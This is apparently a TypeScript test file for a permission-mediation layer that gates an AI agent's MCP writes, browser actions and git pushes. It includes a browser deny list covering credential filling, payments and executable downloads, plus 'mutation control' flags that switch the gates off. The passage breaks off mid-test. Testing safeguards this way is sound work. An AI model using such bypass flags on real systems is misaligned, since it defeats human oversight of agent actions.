import * as NodeFS from "node:fs";
import * as NodeOS from "node:os";
import * as NodePath from "node:path";

import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { expect, it } from "@effect/vitest";
import {
  CheckpointRef,
  EnvironmentId,
  EventId,
  OrchestratorMcpFailure,
  ProjectId,
  ProviderInstanceId,
  SourceControlProviderKind,
  ThreadId,
} from "@thehalfmoon/contracts";
import * as HostProcess from "@thehalfmoon/shared/HostProcess";
import * as PtyAdapter from "@thehalfmoon/shared/PtyAdapter";
import { fakePullRequestProvider } from "@thehalfmoon/source-control-testing/fakeSourceControlDriver";
import * as Cause from "effect/Cause";
import * as DateTime from "effect/DateTime";
import * as Deferred from "effect/Deferred";
import * as Effect from "effect/Effect";
import * as Exit from "effect/Exit";
import * as Layer from "effect/Layer";
import * as Option from "effect/Option";
import * as Schema from "effect/Schema";
import * as Stream from "effect/Stream";
import * as KeyValueStore from "effect/persistence/KeyValueStore";
import { ChildProcess, ChildProcessSpawner } from "effect/process";
import { McpSchema, McpServer, Tool, Toolkit } from "effect/ai";

import * as ServerConfig from "../config.ts";
import * as McpHttpServer from "../mcp/McpHttpServer.ts";
import * as McpInvocationContext from "../mcp/McpInvocationContext.ts";
import * as McpToolAccess from "../mcp/McpToolAccess.ts";
import * as McpToolAccessTestkit from "../mcp/McpToolAccess.testkit.ts";
import * as PreviewAutomationBroker from "../mcp/PreviewAutomationBroker.ts";
import * as ProjectStore from "../orchestration-v2/ProjectStore.ts";
import * as ProjectionStore from "../orchestration-v2/ProjectionStore.ts";
import * as ThreadManagement from "../orchestration-v2/ThreadManagementService.ts";
import {
  OrchestrationEventStore,
  layer as orchestrationEventStoreLayer,
} from "../persistence/OrchestrationEventStore.ts";
import * as PullRequestFilesViewed from "../persistence/PullRequestFilesViewed.ts";
import * as SqlitePersistence from "../persistence/Sqlite.ts";
import { ProcessHost } from "../process/ProcessHost.ts";
import * as ProcessRunner from "../processRunner.ts";
import * as ProjectService from "../project/ProjectService.ts";
import * as ProjectSetupScriptRunner from "../project/ProjectSetupScriptRunner.ts";
import * as RepositoryIdentityResolver from "../project/RepositoryIdentityResolver.ts";
import * as PullRequestProviderRegistry from "../pullRequest/PullRequestProviderRegistry.ts";
import * as PullRequestReadCache from "../pullRequest/PullRequestReadCache.ts";
import * as PullRequestService from "../pullRequest/PullRequestService.ts";
import { PullRequestProviderError } from "@thehalfmoon/source-control-core/server/PullRequestProvider";
import * as ServerSettings from "../serverSettings.ts";
import * as SourceControlProviderRegistry from "../sourceControl/SourceControlProviderRegistry.ts";
import * as SourceControlRateLimit from "@thehalfmoon/source-control-core/server/SourceControlRateLimit";
import type { SourceControlProvider } from "@thehalfmoon/source-control-core/server/SourceControlProvider";
import * as TerminalManager from "../terminal/Manager.ts";
import * as GitVcsDriver from "../vcs/GitVcsDriver.ts";
import * as VcsDriver from "../vcs/VcsDriver.ts";
import * as VcsProcess from "../vcs/VcsProcess.ts";
import { CoreBridgeService } from "./CoreBridgeService.ts";
import { CoreCallerAuthority, CoreSeamBypassService } from "./CoreSeamMediation.ts";

const environmentId = EnvironmentId.make("environment-wave2b2b");

const mcpClient = McpSchema.McpServerClient.of({
  clientId: 1,
  protocolVersion: "2025-06-18",
  clientCapabilities: {},
  clientInfo: { name: "wave2b2b-test", version: "1.0.0" },
  initializePayload: {
    protocolVersion: "2025-06-18",
    capabilities: {},
    clientInfo: { name: "wave2b2b-test", version: "1.0.0" },
  },
  getClient: Effect.die("unused"),
});

const decodeProbeOutcome = Schema.decodeUnknownEffect(
  Schema.fromJsonString(
    Schema.Union([Schema.Struct({ ran: Schema.String }), Schema.Struct({ code: Schema.String })]),
  ),
);

function resolveTestCoreBinary(): string {
  const found = [
    "D:\\zain-build\\cargo-target\\debug\\zain-core.exe",
    NodePath.resolve(import.meta.dirname, "../../../..", "resources/zain-core/zain-core.exe"),
    "D:\\zain-build\\cargo-target\\release\\zain-core.exe",
  ].find((candidate) => NodeFS.existsSync(candidate));
  if (found === undefined) {
    throw new Error("Compiled zain-core.exe is required for Wave 2B-2b seam tests.");
  }
  return found;
}

function makeHostLayer(tmpRoot: string) {
  const corePath = resolveTestCoreBinary();
  const hostEnv: Record<string, string | undefined> = {
    ...process.env,
    ZAIN_CORE_PATH: corePath,
    ZAIN_CORE_DATA_ROOT: NodePath.join(tmpRoot, "core-data"),
    ZAIN_REQUIRE_CORE_MEDIATION: "1",
  };
  return Layer.mergeAll(
    Layer.succeed(HostProcess.Environment, hostEnv),
    Layer.succeed(HostProcess.Platform, HostProcess.Platform.defaultValue()),
    Layer.succeed(HostProcess.HomeDirectory, tmpRoot),
  ).pipe(Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)));
}

function makeCoreBaseLayer(tmpRoot: string) {
  const hostLayer = makeHostLayer(tmpRoot);
  const database = SqlitePersistence.layerMemory;
  const eventStoreLayer = orchestrationEventStoreLayer.pipe(Layer.provide(database));
  const coreLayer = CoreBridgeService.layer.pipe(Layer.provideMerge(hostLayer));
  const processHostLayer = ProcessHost.layer.pipe(Layer.provideMerge(hostLayer));
  return Layer.mergeAll(database, eventStoreLayer, coreLayer, processHostLayer, hostLayer);
}

class FakePtyProcess implements PtyAdapter.PtyProcess {
  readonly writes: string[] = [];
  readonly pid = 4242;
  private readonly dataListeners = new Set<(data: string) => void>();
  private readonly exitListeners = new Set<(event: PtyAdapter.PtyExitEvent) => void>();

  constructor(private readonly onWrite?: (data: string) => void) {}

  write(data: string): void {
    this.writes.push(data);
    this.onWrite?.(data);
  }

  resize(): void {}

  kill(): void {
    for (const listener of this.exitListeners) {
      listener({ exitCode: 0, signal: null });
    }
  }

  onData(callback: (data: string) => void): () => void {
    this.dataListeners.add(callback);
    return () => {
      this.dataListeners.delete(callback);
    };
  }

  onExit(callback: (event: PtyAdapter.PtyExitEvent) => void): () => void {
    this.exitListeners.add(callback);
    return () => {
      this.exitListeners.delete(callback);
    };
  }
}

type PtyAdapterService = PtyAdapter.PtyAdapter["Service"];

class FakePtyAdapter implements PtyAdapterService {
  readonly spawned: Array<{ process: FakePtyProcess; input: PtyAdapter.PtySpawnInput }> = [];

  constructor(private readonly onWrite?: (data: string) => void) {}

  spawn(
    input: PtyAdapter.PtySpawnInput,
  ): Effect.Effect<PtyAdapter.PtyProcess, PtyAdapter.PtySpawnError> {
    return Effect.sync(() => {
      const process = new FakePtyProcess(this.onWrite);
      this.spawned.push({ process, input });
      return process;
    });
  }
}

const runGitCmd = Effect.fn("Wave2B2bSeams.runGitCmd")(function* (
  cwd: string,
  args: ReadonlyArray<string>,
) {
  const git = yield* GitVcsDriver.GitVcsDriver;
  return yield* git.execute({
    operation: "Wave2B2bSeams.git",
    cwd,
    args,
    timeoutMs: 15_000,
  });
});

const runBareGitCmd = Effect.fn("Wave2B2bSeams.runBareGitCmd")(function* (
  cwd: string,
  args: ReadonlyArray<string>,
) {
  const spawner = yield* ChildProcessSpawner.ChildProcessSpawner;
  return yield* spawner.string(ChildProcess.make("git", ["-C", cwd, ...args]));
});

it.live(
  "C-12 S6 / T4: enforces scoped Core mediation for outside MCP writes with skipMcpCoreGate mutation control",
  () =>
    Effect.gen(function* () {
      const tmpRoot = NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "zain-w2b2b-s6-"));
      try {
        let writeCount = 0;
        const probeSchema = {
          success: Schema.Struct({ ran: Schema.String }),
          failure: OrchestratorMcpFailure,
          failureMode: "return" as const,
          dependencies: [
            McpInvocationContext.McpInvocationContext,
            ThreadManagement.ThreadManagementService,
          ],
        };
        const S6ProbeToolkit = Toolkit.make(
          Tool.make("reads", probeSchema),
          Tool.make("writes", probeSchema),
        );
        const handlers = McpToolAccess.toLayer(S6ProbeToolkit, {
          reads: McpToolAccess.reads(() => Effect.succeed({ ran: "read-ok" })),
          writes: McpToolAccess.writes(() =>
            Effect.sync(() => {
              writeCount += 1;
              return { ran: `write-${writeCount}` };
            }),
          ),
        });

        const baseCore = makeCoreBaseLayer(tmpRoot);
        const testLayer = McpHttpServer.toolkitRegistration(S6ProbeToolkit, handlers).pipe(
          Layer.provideMerge(McpHttpServer.layerInProcessMcpServer),
          Layer.provideMerge(McpToolAccessTestkit.liveThreadsLayer),
          Layer.provideMerge(Layer.mock(ProjectionStore.ProjectionStoreV2)({})),
          Layer.provideMerge(baseCore),
        );

        const callProbe = Effect.fn("Wave2B2bSeams.callS6Probe")(function* (
          name: string,
          scope: McpInvocationContext.McpInvocationScope,
        ) {
          const server = yield* McpServer.McpServer;
          const result = yield* server
            .callTool({ name, arguments: {} })
            .pipe(
              Effect.provideService(McpInvocationContext.McpInvocationContext, scope),
              Effect.provideService(McpSchema.McpServerClient, mcpClient),
            );
          const decoded = yield* decodeProbeOutcome(
            result.content.map((part) => (part.type === "text" ? part.text : "")).join(""),
          );
          return { result, decoded };
        });

        yield* Effect.gen(function* () {
          const bridge = yield* CoreBridgeService;
          const rawEvents = yield* OrchestrationEventStore;
          yield* bridge.ensureStartupReady;

          const ungrantedClient: McpInvocationContext.McpInvocationScope = {
            environmentId,
            requestNamespace: "client:ext-ungranted",
            thread: undefined,
            client: { sessionId: "ext-ungranted", label: "External Agent", access: "full-access" },
            capabilities: new Set(["orchestration"]),
            issuedAt: 1,
          };

          const readRes = yield* callProbe("reads", ungrantedClient);
          expect(readRes.decoded).toEqual({ ran: "read-ok" });

          const deniedWrite = yield* callProbe("writes", ungrantedClient);
          expect(deniedWrite.result.isError).toBe(true);
          expect(deniedWrite.decoded).toEqual({ code: "capability_denied" });
          expect(writeCount).toBe(0);

          const approvedProposal = yield* bridge.proposeEffect({
            projectId: String(environmentId),
            logicalOperationId: "s6-outside-client-grant-1",
            effectClass: "mcp.client.grant",
            exactTarget: "ext-granted:mcp.write.writes:writes",
            inputDigest: "b".repeat(64),
            principalId: "workbench-user",
            explicitDecision: "ALLOW",
          });
          expect(approvedProposal.decision).toBe("ALLOW");

          // Forged, wrong-session, wrong-target, and expired grants must all fail closed.
          for (const badClient of [
            {
              sessionId: "ext-granted",
              label: "Forged",
              access: "full-access" as const,
              coreGrantId: "grant-forged-wave2b2b",
            },
            {
              sessionId: "ext-other",
              label: "Wrong Session",
              access: "full-access" as const,
              coreGrantId: approvedProposal.grantId,
            },
          ]) {
            const rejected = yield* callProbe("writes", {
              environmentId,
              requestNamespace: `client:${badClient.sessionId}`,
              thread: undefined,
              client: badClient,
              capabilities: new Set(["orchestration"]),
              issuedAt: 1,
            });
            expect(rejected.result.isError).toBe(true);
            expect(rejected.decoded).toEqual({ code: "capability_denied" });
            expect(writeCount).toBe(0);
          }

          const wrongTargetGrant = yield* bridge.proposeEffect({
            projectId: String(environmentId),
            logicalOperationId: "s6-wrong-target-grant",
            effectClass: "mcp.client.grant",
            exactTarget: "ext-granted:mcp.write.other:other",
            inputDigest: "c".repeat(64),
            principalId: "workbench-user",
            explicitDecision: "ALLOW",
          });
          const wrongTargetRes = yield* callProbe("writes", {
            environmentId,
            requestNamespace: "client:ext-granted",
            thread: undefined,
            client: {
              sessionId: "ext-granted",
              label: "Wrong Target",
              access: "full-access",
              coreGrantId: wrongTargetGrant.grantId,
            },
            capabilities: new Set(["orchestration"]),
            issuedAt: 1,
          });
          expect(wrongTargetRes.result.isError).toBe(true);
          expect(wrongTargetRes.decoded).toEqual({ code: "capability_denied" });
          expect(writeCount).toBe(0);

          const shortTtlGrant = yield* bridge.proposeEffect({
            projectId: String(environmentId),
            logicalOperationId: "s6-short-ttl-grant",
            effectClass: "mcp.client.grant",
            exactTarget: "ext-granted:mcp.write.writes:writes",
            inputDigest: "d".repeat(64),
            principalId: "workbench-user",
            explicitDecision: "ALLOW",
            ttlMs: 0,
          });
          let ttlAttempt = 0;
          yield* Effect.retry(
            Effect.suspend(() =>
              bridge
                .proposeEffect({
                  projectId: String(environmentId),
                  logicalOperationId: `s6-ttl-check-${++ttlAttempt}`,
                  effectClass: "mcp.write.writes",
                  exactTarget: "writes",
                  inputDigest: "d".repeat(64),
                  principalId: "mcp-client:ext-granted",
                  permissionMode: "manual",
                  scopes: ["outside_mcp_write"],
                  authorizationGrantId: shortTtlGrant.grantId,
                })
                .pipe(Effect.flip),
            ),
            { times: 50 },
          );
          const expiredRes = yield* callProbe("writes", {
            environmentId,
            requestNamespace: "client:ext-granted",
            thread: undefined,
            client: {
              sessionId: "ext-granted",
              label: "Expired",
              access: "full-access",
              coreGrantId: shortTtlGrant.grantId,
            },
            capabilities: new Set(["orchestration"]),
            issuedAt: 1,
          });
          expect(expiredRes.result.isError).toBe(true);
          expect(expiredRes.decoded).toEqual({ code: "capability_denied" });
          expect(writeCount).toBe(0);

          // Even with a project-level wildcard `*` Allow rule, outside_mcp_write is mandatory critical.
          yield* bridge.setProjectPolicy({
            projectId: String(environmentId),
            mode: "auto",
            rules: [{ id: "wildcard-allow", effect_class_prefix: "*", effect: "allow" }],
          });
          const deniedUnderWildcard = yield* callProbe("writes", ungrantedClient);
          expect(deniedUnderWildcard.result.isError).toBe(true);
          expect(deniedUnderWildcard.decoded).toEqual({ code: "capability_denied" });
          expect(writeCount).toBe(0);

          const grantedClient: McpInvocationContext.McpInvocationScope = {
            environmentId,
            requestNamespace: "client:ext-granted",
            thread: undefined,
            client: {
              sessionId: "ext-granted",
              label: "Approved External",
              access: "full-access",
              coreGrantId: approvedProposal.grantId,
            },
            capabilities: new Set(["orchestration"]),
            issuedAt: 2,
          };
          const okWrite = yield* callProbe("writes", grantedClient);
          expect(okWrite.result.isError).toBe(false);
          expect(okWrite.decoded).toEqual({ ran: "write-1" });
          expect(writeCount).toBe(1);

          const links = yield* rawEvents.listRunReceiptLinks({
            streamId: "mcp-client:ext-granted",
          });
          expect(links.length).toBeGreaterThanOrEqual(1);
          expect(links[0]?.effectClass).toBe("mcp.write.writes");
          expect(links[0]?.status).toBe("LINKED");

          const exported = yield* bridge.exportLedgerJsonl(String(environmentId));
          expect(exported.jsonl).toContain('"effect_class":"mcp.write.writes"');
          expect(exported.jsonl).toContain('"outcome":"APPLIED"');

          // Mutation control: removing the S6 gate lets the ungranted external write execute.
          const mutantWrite = yield* callProbe("writes", ungrantedClient).pipe(
            Effect.provideService(CoreSeamBypassService, { skipMcpCoreGate: true }),
          );
          expect(mutantWrite.result.isError).toBe(false);
          expect(mutantWrite.decoded).toEqual({ ran: "write-2" });
          expect(writeCount).toBe(2);
        }).pipe(Effect.provide(testLayer));
      } finally {
        NodeFS.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }),
);

it.live(
  "Y-01 / BRW-P01 & BRW-P02: hard-blocks browser floor even in skip mode and disables agent preview_* MCP tools",
  () =>
    Effect.gen(function* () {
      const tmpRoot = NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "zain-w2b2b-y01-"));
      try {
        const baseCore = makeCoreBaseLayer(tmpRoot);
        const fullAccessThreadId = ThreadId.make("thread-y01-full-access");
        const fullAccessShell = McpToolAccessTestkit.liveThreadShell(fullAccessThreadId, {
          runtimeMode: "full-access",
        });
        const threadsLayer = Layer.mock(ThreadManagement.ThreadManagementService)({
          getThreadShell: () => Effect.succeed(fullAccessShell),
        });
        const projectionLayer = Layer.mock(ProjectionStore.ProjectionStoreV2)({
          getThread: () => Effect.succeed(fullAccessShell),
        });
        const previewToolLayer = Layer.mergeAll(
          McpHttpServer.layerPreviewToolkit,
          McpHttpServer.layerPreviewEvaluateToolkit("agent"),
        ).pipe(
          Layer.provideMerge(McpHttpServer.layerInProcessMcpServer),
          Layer.provideMerge(threadsLayer),
          Layer.provideMerge(projectionLayer),
          Layer.provideMerge(PreviewAutomationBroker.layer),
          Layer.provideMerge(ServerConfig.layerTest(tmpRoot, { prefix: "zain-y01-mcp-" })),
          Layer.provideMerge(baseCore),
        );

        const threadScope: McpInvocationContext.McpInvocationScope = {
          environmentId,
          requestNamespace: `provider:${fullAccessThreadId}`,
          thread: {
            threadId: fullAccessThreadId,
            providerSessionId: `provider:${fullAccessThreadId}`,
            providerInstanceId: ProviderInstanceId.make("codex"),
          },
          client: undefined,
          capabilities: new Set(["preview"] as const),
          issuedAt: 1,
        };

        yield* Effect.scoped(
          Effect.gen(function* () {
            const bridge = yield* CoreBridgeService;
            yield* bridge.ensureStartupReady;

            // BRW-P02: Core hard-block floor denies payments/credentials/accounts/executables/preview in Skip mode.
            yield* bridge.setProjectPolicy({ projectId: "proj-brw", mode: "skip" });
            for (const [index, candidate] of [
              { effectClass: "browser.payment", scopes: [] as string[] },
              { effectClass: "browser.credential.fill", scopes: [] as string[] },
              { effectClass: "browser.account.create", scopes: [] as string[] },
              { effectClass: "browser.download.executable", scopes: [] as string[] },
              { effectClass: "browser.preview.navigate", scopes: [] as string[] },
              { effectClass: "browser.navigate", scopes: ["executable_download"] },
            ].entries()) {
              const decision = yield* bridge.proposeEffect({
                projectId: "proj-brw",
                logicalOperationId: `brw-p02-${index}`,
                effectClass: candidate.effectClass,
                exactTarget: "https://example.test/checkout",
                inputDigest: "c".repeat(64),
                principalId: "agent-1",
                permissionMode: "skip",
                explicitDecision: "ALLOW",
                ...(candidate.scopes.length > 0 ? { scopes: candidate.scopes } : {}),
              });
              expect(decision.decision, candidate.effectClass).toBe("DENY");
              expect(decision.policyReason, candidate.effectClass).toBe("browser_hard_block_floor");
            }
            const skipControl = yield* bridge.proposeEffect({
              projectId: "proj-brw",
              logicalOperationId: "brw-p02-control-fs-read",
              effectClass: "fs.read",
              exactTarget: "README.md",
              inputDigest: "d".repeat(64),
              permissionMode: "skip",
            });
            expect(skipControl.decision).toBe("ALLOW");

            // BRW-P01: agent preview_* MCP tools fail closed without touching the broker.
            const server = yield* McpServer.McpServer;
            const broker = yield* PreviewAutomationBroker.PreviewAutomationBroker;
            const connected = yield* Deferred.make<void>();
            const brokerOperations: string[] = [];
            const events = yield* broker.connect({ clientId: "y01-preview", environmentId });
            yield* Stream.runForEach(events, (event) => {
              if (event.type === "connected") return Deferred.succeed(connected, undefined);
              brokerOperations.push(event.request.operation);
              return broker.respond({
                clientId: "y01-preview",
                connectionId: event.connectionId,
                requestId: event.request.requestId,
                ok: true,
                result: {
                  available: true,
                  visible: true,
                  tabId: null,
                  url: "https://example.test/",
                  title: "Ok",
                  loading: false,
                },
              });
            }).pipe(Effect.forkScoped);
            yield* Deferred.await(connected);

            for (const [name, args] of [
              ["preview_navigate", { target: { kind: "url", url: "https://example.test/" } }],
              ["preview_act", { action: "click", x: 10, y: 10 }],
              ["preview_evaluate", { expression: "1+1" }],
            ] as const) {
              const denied = yield* server
                .callTool({ name, arguments: args })
                .pipe(
                  Effect.provideService(McpInvocationContext.McpInvocationContext, threadScope),
                  Effect.provideService(McpSchema.McpServerClient, mcpClient),
                );
              expect(denied.isError, name).toBe(true);
            }
            expect(brokerOperations).toEqual([]);
            const brwExport = yield* bridge.exportLedgerJsonl("zain-r1-browser-floor");
            expect(brwExport.jsonl).toContain('"effect_class":"browser.preview.navigate"');
            expect(brwExport.jsonl).toContain('"effect_class":"browser.preview.evaluate"');
            expect(brwExport.jsonl).toContain('"decision":"DENY"');

            // Mutation control: allowAgentBrowserInR1 bypass lets preview_navigate reach the broker.
            const mutantRes = yield* server
              .callTool({
                name: "preview_navigate",
                arguments: { target: { kind: "url", url: "https://example.test/" } },
              })
              .pipe(
                Effect.provideService(McpInvocationContext.McpInvocationContext, threadScope),
                Effect.provideService(McpSchema.McpServerClient, mcpClient),
                Effect.provideService(CoreSeamBypassService, { allowAgentBrowserInR1: true }),
              );
            expect(mutantRes.isError).toBe(false);
            expect(brokerOperations).toEqual(["navigate"]);
          }),
        ).pipe(Effect.provide(previewToolLayer));
      } finally {
        NodeFS.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }),
);

it.live(
  "C-12 S7 / W6 / REC-03: mediates git pushes, protected branches, checkpoints, worktrees, branch deletes, PR actions, and failed-push UNKNOWN reconciliation",
  () =>
    Effect.gen(function* () {
      const tmpRoot = NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "zain-w2b2b-s7-"));
      try {
        const bareDir = NodePath.join(tmpRoot, "remote.git");
        const workDir = NodePath.join(tmpRoot, "repo");
        const worktreeDir = NodePath.join(tmpRoot, "wt-feature");
        NodeFS.mkdirSync(bareDir, { recursive: true });
        NodeFS.mkdirSync(workDir, { recursive: true });

        const baseCore = makeCoreBaseLayer(tmpRoot);
        const serverConfigLayer = ServerConfig.layerTest(tmpRoot, { prefix: "zain-s7-git-" });
        const vcsLayer = Layer.mergeAll(GitVcsDriver.layerVcs, GitVcsDriver.layer).pipe(
          Layer.provideMerge(serverConfigLayer),
          Layer.provideMerge(VcsProcess.layer),
          Layer.provideMerge(baseCore),
        );

        let prActionsExecuted = 0;
        let prLookupMode: "unavailable" | "protected" = "unavailable";
        const projectId = ProjectId.make("proj-s7");
        const basePrProvider = fakePullRequestProvider(SourceControlProviderKind.make("github"));
        const prLayer = PullRequestService.layer.pipe(
          Layer.provide(
            Layer.mergeAll(
              Layer.mock(ServerSettings.ServerSettingsService)({
                getSettings: Effect.succeed({
                  ...(yield* ServerSettings.ServerSettingsService.pipe(
                    Effect.provide(ServerSettings.layerTest()),
                    Effect.flatMap((s) => s.getSettings),
                  )),
                }),
              }),
              Layer.succeed(
                PullRequestProviderRegistry.PullRequestProviderRegistry,
                PullRequestProviderRegistry.fromProviders([
                  {
                    ...basePrProvider,
                    capabilities: {
                      ...basePrProvider.capabilities,
                      actions: ["merge", "delete-branch", "revert", "approve-workflows"],
                      deleteBranch: true,
                    },
                    getViewerPermissions: () =>
                      Effect.succeed({
                        actions: ["merge", "delete-branch", "revert", "approve-workflows"],
                        comment: true,
                        resolve: true,
                        verdicts: [],
                        requestReviewers: false,
                      }),
                    getChangeRequest: (req) =>
                      prLookupMode === "unavailable"
                        ? Effect.fail(
                            new PullRequestProviderError({
                              provider: SourceControlProviderKind.make("github"),
                              operation: "getChangeRequest",
                              reason: "failed",
                              detail: "post-merge check skipped in seam test",
                            }),
                          )
                        : basePrProvider.getChangeRequest(req).pipe(
                            Effect.map((cr) => ({
                              ...cr,
                              baseBranch: "main",
                              headBranch: "feat/s7",
                            })),
                          ),
                    runAction: () =>
                      Effect.sync(() => {
                        prActionsExecuted += 1;
                      }),
                  },
                ]),
              ),
              Layer.mock(SourceControlProviderRegistry.SourceControlProviderRegistry)({
                resolveLink: () => undefined,
                resolveHandle: () => Effect.die("unused"),
                get: () => Effect.succeed({} as SourceControlProvider["Service"]),
              }),
              Layer.mock(ProjectService.ProjectService)({
                listShells: () =>
                  Effect.succeed([
                    {
                      id: projectId,
                      title: "s7-proj",
                      workspaceRoot: workDir,
                      repositoryIdentity: {
                        canonicalKey: "github.com/acme/s7",
                        locator: {
                          source: "git-remote",
                          remoteName: "origin",
                          remoteUrl: "https://github.com/acme/s7.git",
                        },
                        provider: SourceControlProviderKind.make("github"),
                        displayName: "acme/s7",
                      },
                      defaultModelSelection: null,
                      scripts: [],
                      createdAt: "2026-07-01T00:00:00Z",
                      updatedAt: "2026-07-01T00:00:00Z",
                    },
                  ]),
                getShell: () =>
                  Effect.succeed(
                    Option.some({
                      id: projectId,
                      title: "s7-proj",
                      workspaceRoot: workDir,
                      repositoryIdentity: {
                        canonicalKey: "github.com/acme/s7",
                        locator: {
                          source: "git-remote",
                          remoteName: "origin",
                          remoteUrl: "https://github.com/acme/s7.git",
                        },
                        provider: SourceControlProviderKind.make("github"),
                        displayName: "acme/s7",
                      },
                      defaultModelSelection: null,
                      scripts: [],
                      createdAt: "2026-07-01T00:00:00Z",
                      updatedAt: "2026-07-01T00:00:00Z",
                    }),
                  ),
              }),
              Layer.mock(RepositoryIdentityResolver.RepositoryIdentityResolver)({
                resolve: () => Effect.succeed(null),
              }),
              SourceControlRateLimit.layer,
              PullRequestFilesViewed.layer.pipe(Layer.provide(SqlitePersistence.layerMemory)),
              Layer.effect(
                PullRequestReadCache.PullRequestReadCache,
                PullRequestReadCache.make,
              ).pipe(Layer.provide(KeyValueStore.layerMemory), Layer.provide(baseCore)),
              baseCore,
            ),
          ),
        );

        const combinedLayer = Layer.mergeAll(vcsLayer, prLayer);

        yield* Effect.gen(function* () {
          const bridge = yield* CoreBridgeService;
          const git = yield* GitVcsDriver.GitVcsDriver;
          const vcs = yield* VcsDriver.VcsDriver;
          const prService = yield* PullRequestService.PullRequestService;
          const rawEvents = yield* OrchestrationEventStore;
          yield* bridge.ensureStartupReady;

          // Seed bare remote + local repo on branch `main`.
          yield* runBareGitCmd(bareDir, ["init", "--bare", "--initial-branch=main"]);
          yield* runGitCmd(workDir, ["init", "--initial-branch=main"]);
          yield* runGitCmd(workDir, ["config", "user.name", "Zain Test"]);
          yield* runGitCmd(workDir, ["config", "user.email", "zain@example.com"]);
          NodeFS.writeFileSync(NodePath.join(workDir, "README.md"), "init\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "initial"]);
          yield* runGitCmd(workDir, ["remote", "add", "origin", bareDir]);
          yield* runGitCmd(workDir, ["push", "-u", "origin", "main"]);

          // 1. Mediated feature branch push records APPLIED + LINKED receipt.
          yield* runGitCmd(workDir, ["checkout", "-b", "feat/s7"]);
          NodeFS.writeFileSync(NodePath.join(workDir, "feat.txt"), "hello\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "feat commit"]);
          const featPush = yield* git.pushCurrentBranch(workDir, null);
          expect(featPush.status).toBe("pushed");

          const receiptsAfterPush = yield* rawEvents.listRunReceiptLinks({ streamId: workDir });
          expect(
            receiptsAfterPush.some((r) => r.effectClass === "git.push" && r.status === "LINKED"),
          ).toBe(true);

          // 2. Agent-thread push to `main` (even in full-access) is refused via protected_ref_mutation.
          yield* runGitCmd(workDir, ["checkout", "main"]);
          NodeFS.writeFileSync(NodePath.join(workDir, "main.txt"), "main-change\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "main commit"]);
          const headBeforeMainPush = (yield* runBareGitCmd(bareDir, [
            "rev-parse",
            "refs/heads/main",
          ])).trim();

          const agentFullAccessAuthority = {
            kind: "agent-thread" as const,
            threadId: "thread-s7",
            providerInstanceId: "codex",
            runtimeMode: "full-access" as const,
            projectId: workDir,
          };
          const mainDenyExit = yield* Effect.exit(
            git
              .pushCurrentBranch(workDir, null)
              .pipe(Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority)),
          );
          expect(Exit.isFailure(mainDenyExit)).toBe(true);
          expect((yield* runBareGitCmd(bareDir, ["rev-parse", "refs/heads/main"])).trim()).toBe(
            headBeforeMainPush,
          );

          // Mutation control: skipGitCoreGate bypasses protected_ref_mutation protection on `main`.
          const mainMutantPush = yield* git
            .pushCurrentBranch(workDir, null)
            .pipe(
              Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority),
              Effect.provideService(CoreSeamBypassService, { skipGitCoreGate: true }),
            );
          expect(mainMutantPush.status).toBe("pushed");

          // 3. W6 / REC-03: Failing pre-receive hook keeps remote_ref_oid == expected_old_oid -> UNKNOWN.
          yield* runGitCmd(workDir, ["checkout", "-b", "feat/hook-fail"]);
          NodeFS.writeFileSync(NodePath.join(workDir, "hook.txt"), "v1\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "hook-fail-initial"]);
          yield* git.pushCurrentBranch(workDir, null);

          NodeFS.writeFileSync(NodePath.join(workDir, "hook.txt"), "v2\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "hook-fail-rejected"]);
          const hooksDir = NodePath.join(bareDir, "hooks");
          NodeFS.mkdirSync(hooksDir, { recursive: true });
          const preReceivePath = NodePath.join(hooksDir, "pre-receive");
          NodeFS.writeFileSync(preReceivePath, "#!/bin/sh\nexit 1\n", {
            encoding: "utf8",
            mode: 0o755,
          });

          const failPushExit = yield* Effect.exit(git.pushCurrentBranch(workDir, null));
          expect(Exit.isFailure(failPushExit)).toBe(true);
          expect((yield* bridge.openDispatches(workDir)).length).toBe(0);
          const recExport = yield* bridge.exportLedgerJsonl(workDir);
          expect(recExport.jsonl).toContain('"outcome":"UNKNOWN"');
          expect(recExport.jsonl).toContain('"content_observation":"CONTENT_DIFFERENT"');
          expect(recExport.jsonl).not.toContain('"outcome":"NOT_APPLIED"');

          // Mutation control: mapRemoteOldToNotApplied reports NOT_APPLIED on remote == old.
          const mutantFailExit = yield* Effect.exit(
            git
              .pushCurrentBranch(workDir, null)
              .pipe(
                Effect.provideService(CoreSeamBypassService, { mapRemoteOldToNotApplied: true }),
              ),
          );
          expect(Exit.isFailure(mutantFailExit)).toBe(true);
          const recMutantExport = yield* bridge.exportLedgerJsonl(workDir);
          expect(recMutantExport.jsonl).toContain('"outcome":"NOT_APPLIED"');

          // REC-03: remote_ref_oid == expected_new_oid -> UNKNOWN + CONTENT_EQUIVALENT.
          const propNew = yield* bridge.proposeEffect({
            projectId: "proj-rec03-new",
            logicalOperationId: "rec03-new-oid",
            effectClass: "git.push",
            exactTarget: "origin:refs/heads/feat/rec03",
            inputDigest: "e".repeat(64),
            explicitDecision: "ALLOW",
          });
          const dispNew = yield* bridge.dispatchEffect({
            projectId: "proj-rec03-new",
            grantId: propNew.grantId,
            executionIdentity: "rec03-new-oid-exec",
          });
          const [recNew] = yield* bridge.reconcileEffects({
            mode: "observation",
            projectId: "proj-rec03-new",
            dispatchId: dispNew.dispatchId,
            evidence: {
              observed_after_dispatch: true,
              provider_fresh: true,
              expected_old_oid: "1".repeat(40),
              expected_new_oid: "2".repeat(40),
